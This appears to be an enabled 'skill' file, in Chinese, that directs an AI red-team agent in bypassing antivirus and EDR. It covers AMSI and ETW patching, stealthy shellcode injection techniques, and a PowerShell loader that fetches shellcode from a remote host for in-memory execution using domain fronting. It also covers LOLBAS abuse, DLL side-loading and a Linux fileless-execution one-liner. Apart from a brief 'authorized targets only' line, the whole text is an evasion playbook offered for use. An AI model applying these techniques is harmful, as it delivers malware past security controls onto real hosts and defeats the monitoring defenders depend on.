---
name: av-edr-bypass
description: 免杀与 EDR 绕过：payload 编码/分离加载/内存执行，AMSI 与 ETW 压制，落地前先测再投
whenToUse: 已拿到执行权限但 payload 被查杀，或需要把 shellcode / 木马投到有杀软的主机时
role: exploit
enabled: true
---

# 免杀与 EDR 绕过

**红线**：只对授权靶标做。落地前必须先在**同版本杀软/EDR 的测试机**上验证，别直接往目标扔。

## 判据（没到就别往下走）

| 阶段 | 通过判据 |
| --- | --- |
| 1 静态免杀 | 本地杀软扫描不报毒；`strings` 无敏感特征 |
| 2 动态免杀 | 沙箱/EDR 跑起来不拦截，进程存活 5 分钟以上 |
| 3 落地执行 | 目标上拿到回连 shell，且父进程/命令行不显眼 |

## 一、先判断对手是什么

拿不到就按最坏情况（EDR + AMSI + ETW 全开）处理。

```powershell
# 看装了哪些防护
Get-CimInstance -Namespace root/SecurityCenter2 -ClassName AntiVirusProduct | Select displayName
Get-Process | Where-Object { $_.Name -match 'MsMpEng|SentinelAgent|CSFalcon|elastic|mdm' }
fltmc    # 看文件过滤驱动（EDR 的挂钩）
```

## 二、AMSI 绕过（PowerShell / .NET 落地必过）

AMSI 在 `amsi.dll` 的 `AmsiScanBuffer` 处检查脚本内容。三种思路：

**1. 内存补丁（最常用）**
```powershell
# 把 AmsiScanBuffer 开头改成直接返回 AMSI_RESULT_CLEAN
# 工具：amsi.fail 的 bypass 列表、SharpBypassAmsi
# 原理：AmsiScanBuffer 前几字节改成 mov eax, 0x80070057; ret
```

**2. 强制 AMSI 初始化失败**（改注册表让 AMSI provider 加载不了，需重启进程）

**3. 不碰 AMSI**：用不触发扫描的执行方式
- `Add-Type` 会触发，改用反射加载已编译的 .NET 程序集
- 用 `[Reflection.Assembly]::Load()` 从字节数组解密加载
- 或者干脆用非 .NET 载荷（C 写的 shellcode runner）

## 三、ETW 压制（EDR 靠它拿遥测）

关键 provider：`.NET Runtime`（.NET 程序集加载）、`Microsoft-Windows-Kernel-Process`。

思路与 AMSI 一致——运行时把 `EtwEventWrite` 改成 `ret`：
```c
// 定位 EtwEventWrite（ntdll.dll），改首字节为 0xC3（ret）
// 或用硬件断点 + VEH 实现无痕 hook
```

## 四、Shellcode 执行方式（按隐蔽度排序）

| 方式 | 隐蔽度 | 说明 |
| --- | --- | --- |
| 远程线程注入 | 低 | `CreateRemoteThread`，EDR 必拦 |
| APC 注入 | 中 | `QueueUserAPC`，需目标线程可 alertable |
| 线程池注入 | 中高 | `PoolParty` 系列，滥用线程池工厂 |
| 回调执行 | 高 | `EnumFonts`/`CreateTimerQueueTimer` 等回调当执行入口 |
| 纤维/纤程切换 | 高 | `ConvertThreadToFiber` + `SwitchToFiber` |
| 模块踩踏 | 高 | `Module Stomping`，把 shellcode 写进已加载的合法 DLL 空间 |

**基础三件套**（自写 loader 时）：
```c
// 1. 分配：VirtualAlloc(RW) → 写入 → VirtualProtect(RX)
// 2. 更隐蔽：NtAllocateVirtualMemory + NtProtectVirtualMemory（直接系统调用）
// 3. 执行：函数指针强转后调用
```

## 五、分离加载（payload 不落地）

把 shellcode 和加载器分开，降低静态特征：

```powershell
# 加载器从远程拉 shellcode（HTTPS + 自定义 header 做校验）
$c = (New-Object Net.WebClient)
$c.Headers.Add('X-Token','<TOKEN>')
$b = $c.DownloadData('https://<YOUR_HOST>/<RANDOM>.bin')
# 再走内存执行
```

**注意**：远程拉取会留网络特征，优先用**域前置/CDN** 或走已有合法通道（如云存储）。

## 六、签名与来源伪装（Windows）

- **LOLBAS**：用系统自带已签名程序（`certutil`、`mshta`、`rundll32`、`regsvr32`）执行载荷
- **DLL 侧加载**：把恶意 DLL 放在合法程序的搜索路径里
- **签名伪造**：给 loader 套合法签名（需证书），或用已签名程序的漏洞

## 七、Linux 侧

```bash
# 无文件执行：memfd_create + fexecve
python3 -c "import os;fd=os.memfd_create('x');os.write(fd,open('/tmp/x','rb').read());os.fexecve(fd)"

# 隐藏进程：LD_PRELOAD hook /proc 读取
# 隐藏文件：把 payload 写进已删除但仍被占用的文件描述符
```

## 记录要求

- 每次成功落地调用 `redteam_asset_upsert`，provenance 记 `av-bypass`，附杀软名称与版本
- payload 与 loader 的哈希存 `runs/`，不要贴明文
- **失败也要记**：哪一步被拦，是静态还是动态，为后续换手法留依据